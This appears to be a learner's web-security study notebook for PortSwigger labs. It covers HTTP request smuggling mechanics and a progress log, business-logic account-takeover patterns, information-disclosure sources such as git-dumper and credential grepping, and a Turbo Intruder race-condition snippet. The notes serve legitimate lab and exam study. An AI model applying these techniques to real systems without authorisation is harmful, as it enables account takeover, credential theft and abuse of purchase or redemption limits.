- [ ] [Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync/lab-client-side-desync)
- [ ] [Server-side pause-based request smuggling](https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync/lab-server-side-pause-based-request-smuggling)

### Progress log

| Date | What I did | What blocked me | Resolved by |
|---|---|---|---|
| 2026-09-17 | Started the HTTP request smuggling topic; wrote this section | — | — |
| 2026-09-17 | Working the basic TE.CL lab | Did not know where the `5c` chunk size comes from | It is hex(92) = byte length of the smuggled request, `GPOST` through `x=1`, CRLF = 2 bytes, terminator not counted |
| 2026-09-17 | TE.CL payload returned nothing | Chunk-size line was left EMPTY — chunked body must start with a hex size line | Hex tab offset subtraction, or right-click → Change body encoding and let Burp generate it |
| 2026-09-17 | Asked whether HTTP/2 can still be smuggled | Assumed "modern stack = HTTP/2 = safe" | h2 end-to-end is immune, but the CDN downgrade to HTTP/1.1 is where the bug lives; h2 also adds CRLF injection that HTTP/1.1 never had |
| 2026-09-17 | Asked whether "accepts HTTP/1.1" is a Low finding | Confused a *precondition* with a *vulnerability* | It is not a finding at all. Severity comes from demonstrated cross-user impact, not from observed architecture |
| 2026-09-17 | **Solved basic CL.TE and basic TE.CL** | — | — |
| 2026-09-18 | Revealed the header (`X-YcCTuv-Ip`), then nested the admin request inside `search=` | Treated the reflected sink as part of step 2 | The sink is step-1 scaffolding only. After `search=` is a VALUE; after `0\\r\\n\\r\\n` is a REQUEST |
| 2026-09-18 | Reveal front-end request rewriting lab | Got `500`. Chunk size `40` was correct, but I used the **TE.CL wrapper on a CL.TE target** — the brief said the front-end does not support chunked | Front-end cannot do chunked → it uses CL → CL.TE. Also: the lab is TWO smuggles — reveal the header name first, forge it second |
| 2026-09-17 | Built the TE.CL bypass payload (`87` = 135 bytes, delete carlos) — chunk size and outer `CL: 4` both correct | — | — |
| 2026-09-17 | Bypass front-end controls (CL.TE): built the payload from the timing probe | Kept `Content-Length: 4` from the probe, so the smuggled `GET /admin` never left the front-end | Probe starves, exploit delivers. In CL.TE the outer CL must be HONEST = 5 + len(smuggled) |
| 2026-09-17 | Wrote `chunksize.py` | Counting chunk bytes by hand is slow and error-prone | Script rebuilds the request as headers + CRLFCRLF + body, so trailing-newline noise cannot change the count |

> Keep filling this table. In smuggling the *blocker* column is worth more than the solution column — the same four mistakes (h2 instead of h1, auto Content-Length, separate connections, decimal chunk size) cause almost every failure, and writing them down is what stops the fifth repeat.

### Knowledge checkpoint — 2026-09-17

What is settled, in my own words. Anything not on this list is still theory I have read but not used.

**The mechanism**

- Smuggling is not an injection into a parameter, it is an injection into the **connection**. Every other bug is about *what* I send; this one is about *where the request ends*.
- Two servers read the same bytes. Disagree by one byte → the leftover bytes become the **prefix of the next request on that socket**, and that request belongs to someone else.
- Therefore: **the evidence never appears in the response to the request I attacked with.** It appears in the *next* response. This is why "I sent it once and the response looked normal" proves nothing.
- The disagreement exists because HTTP/1.1 has two ways to state body length (`Content-Length`, `Transfer-Encoding: chunked`). The RFC says TE wins. Real servers disagree. That disagreement *is* the bug.

**The numbers in a TE.CL payload — one is measured, one is a trap**

- `5c` is **measured**: hex for 92 = the number of bytes in the smuggled request, from the `G` of `GPOST` through the last byte of the body.
- `Content-Length: 4` is **chosen**: a deliberate lie, exactly `5` `c` `\r` `\n`, so the back-end stops early and leaves the rest on the socket.
- Counting rules that decide whether I get `5c` right:
  - every line ending is **two** bytes (`\r\n`) — Burp draws one newline and sends two
  - the chunk data **stops at the body**; the CRLF after it and the `0` line are framing, not data
  - chunk sizes are **hexadecimal** — `10` means 16
- The chunk-size line is **never optional**. A chunked body must begin with a hex size line; leaving it empty gives `400 Bad Request`.
- Every edit to the smuggled request (new path, extra header, longer cookie) changes the size. "It worked a minute ago" is almost always a stale chunk size.

**HTTP/2**

- HTTP/2 **end to end** is structurally immune — length is a property of the DATA frames, not text to parse. Nothing to disagree about.
- But that does **not** invert: "speaks HTTP/1.1" ≠ vulnerable. A correct HTTP/1.1 chain is fine. The bug is the disagreement between two specific parsers, never the protocol version.
- Almost nobody runs h2 end to end. The CDN downgrades h2 → HTTP/1.1 for the origin, and **the rewrite is where the bug lives** → H2.CL / H2.TE / H2.0.
- HTTP/2 also *adds* surface HTTP/1.1 never had: h2 headers are binary length-prefixed, so a raw `\r\n` inside a value is legal data. After downgrade it becomes a real header separator → CRLF injection, up to splitting off a whole second request. Also works in pseudo-headers (`:path`, `:method`, `:authority`).

**Severity — what I would actually put in a report**

- "Server accepts HTTP/1.1" is **not a finding**. Not Low, not Informational. Reporting it costs credibility on everything else.
- Severity comes from **demonstrated cross-user impact**, never from observed architecture:
  - precondition I noticed → "the front-end downgrades to HTTP/1.1"
  - evidence → `Unrecognized method GPOST`
  - impact → someone else's `session=` cookie inside my comment
- "Use HTTP/2 end to end" belongs in the *Remediation* paragraph of a finding I already proved, not in the findings list.

**Tooling**

- **HTTP Request Smuggler is a detector, not an exploiter.** It finds the desync; the payload is still my job.
- Its results land as **Burp scanner issues** (Dashboard → Issue activity), *not* in the extension's own tab. That tab holds tuning knobs only.
- It does **not** count bytes for me in Repeater and will not repair a hand-written payload. `Smuggle attack (CL.TE / TE.CL)` hands off to **Turbo Intruder**, which recomputes the chunk size at runtime.
- Four Burp settings silently destroy the payload, and they caused more lost time than the concept did: HTTP/2 default on, "Update Content-Length" ticked, requests on separate connections, decimal chunk size.

**Still theory — read but not yet done by hand**

```
capture other users' requests · reflected XSS via smuggling · cache poisoning / deception
response queue poisoning · H2.CL / H2.TE · CRLF injection in h2 · request tunnelling
CL.0 · client-side desync · pause-based desync
```

### Tooling I built

`/home/kali/htb/swigger/chunksize.py` — feed it the smuggled request, get the byte breakdown, the TE.CL chunk size in hex, and the CL.TE outer `Content-Length` (= size + 5 for `0\r\n\r\n`). Normalises line endings and discards trailing blank lines, so editor noise cannot change the answer.

```bash
./chunksize.py smuggled.txt                  # breakdown + both numbers
xclip -o | ./chunksize.py -q                 # just the hex
./chunksize.py smuggled.txt --wrap te.cl --host TARGET.web-security-academy.net
```

**Reference:** [PortSwigger — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling) · [Finding](https://portswigger.net/web-security/request-smuggling/finding) · [Exploiting](https://portswigger.net/web-security/request-smuggling/exploiting) · [Advanced](https://portswigger.net/web-security/request-smuggling/advanced) · [Browser-powered](https://portswigger.net/web-security/request-smuggling/browser) · [HTTP Desync Attacks: Request Smuggling Reborn](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)

---

# Business Logic Vulnerabilities

**When to look for it:** multi-step flows (login, registration, checkout, reset, role select), trust in client-side values, assumptions about order/sequence. Exam-relevant kinds lead to account takeover / privilege escalation — NOT e-commerce "infinite money" (that does not map to the exam stages).

### Exam-relevant patterns
```
# Flawed state machine (auth bypass) — privileged default + a step that "fixes" it
#   POST /login → 302 /role-selector (where the real role is set)
#   SKIP /role-selector: change that request's path to /admin (or drop it, browse /admin)
#   → you keep the default admin role.

# Weak isolation on a dual-use endpoint
#   change-password/change-email endpoint that does NOT require the current password
#   → POST with victim's username → take over the account

# 2FA logic — complete step 1 as you, swap the username before submitting the 2FA code

# Trusting client-side values
#   price / quantity / role / isAdmin submitted in the request body → tamper
#   negative quantity, price=0, currency/rounding abuse

# Inconsistent validation / truncation
#   register "administrator " (trailing space) or long email that truncates to collide with admin
```

> Hunt heuristic: in any multi-step flow ask — what if I skip a step, go out of order, hit the final endpoint directly, or swap another user's identifier? Look for a privileged DEFAULT state that a later step is supposed to downgrade.

### Business Logic — Quick Decision Tree
```
Multi-step flow / client-trusted value?
  ├── skippable step with privileged default → jump to final endpoint (state machine)
  ├── change-pw/email without current pw      → set it for victim
  ├── 2FA                                     → swap username between steps
  └── price/role/qty in request               → tamper, send negative/zero
```

---

# Information Disclosure

**When to look for it:** everywhere — error messages, debug pages, source control, backups, comments, headers. Often the breadcrumb that unlocks another stage (leaked creds, usernames, paths, internal hosts).

### Sources
```
# version control
/.git/           → git-dumper http://TARGET/.git/ out ; git log -p ; grep -ri pass
/.svn/  /.hg/
# backups / temp
index.php~  config.php.bak  .DS_Store  backup.zip  /backup/
# verbose errors / debug
force a type error (array param, bad id) → stack trace leaks paths, SQL, versions
/?debug=true  TRACE method  /actuator  /phpinfo.php
# discoverable content
robots.txt  sitemap.xml  /.well-known/  HTML/JS comments  source maps (.js.map)
# headers
Server, X-Powered-By, X-AspNet-Version, internal hostnames in 301 Location
```

### Exploit chain
```
# 1. leaked internal hostname in a redirect (Docker ID like 914f488c2115) → architecture map
# 2. .git history → old commit with hardcoded API key / DB creds
# 3. debug page → framework + version → known gadget / CVE
```
> On the exam, treat every error page and redirect as data. A leaked username/path/host usually feeds the next stage.

# Race Conditions

**When to look for it:** limit checks (one coupon/vote/redeem per account, withdrawal balance), multi-step state changes, any check-then-use window. 

### Mechanism
Two requests hit the server in the same sub-millisecond window → both pass the same "is it allowed?" check before either commits → limit bypassed (TOCTOU).

### Exploit — single-packet attack
```
# Burp Repeater: add requests to a group → "Send group in parallel (single-packet attack)"
# or Turbo Intruder (race-single-packet-attack.py): queue 20-30 identical requests, openGate to release together
```
```python
engine = RequestEngine(endpoint, concurrentConnections=1, engine=Engine.BURP2)
for i in range(30):
    engine.queue(request, gate='race1')
engine.openGate('race1')
```

### Targets
```
# redeem the same gift-card/coupon code many times before it is marked used
# apply a discount repeatedly ; over-withdraw ; multi-use a one-time token ; bypass "already voted"
```
> Single-packet (HTTP/2) removes network jitter so all requests arrive together. Helper: `../../toolkit/tools/turbo_intruder_bruteforce.py`.


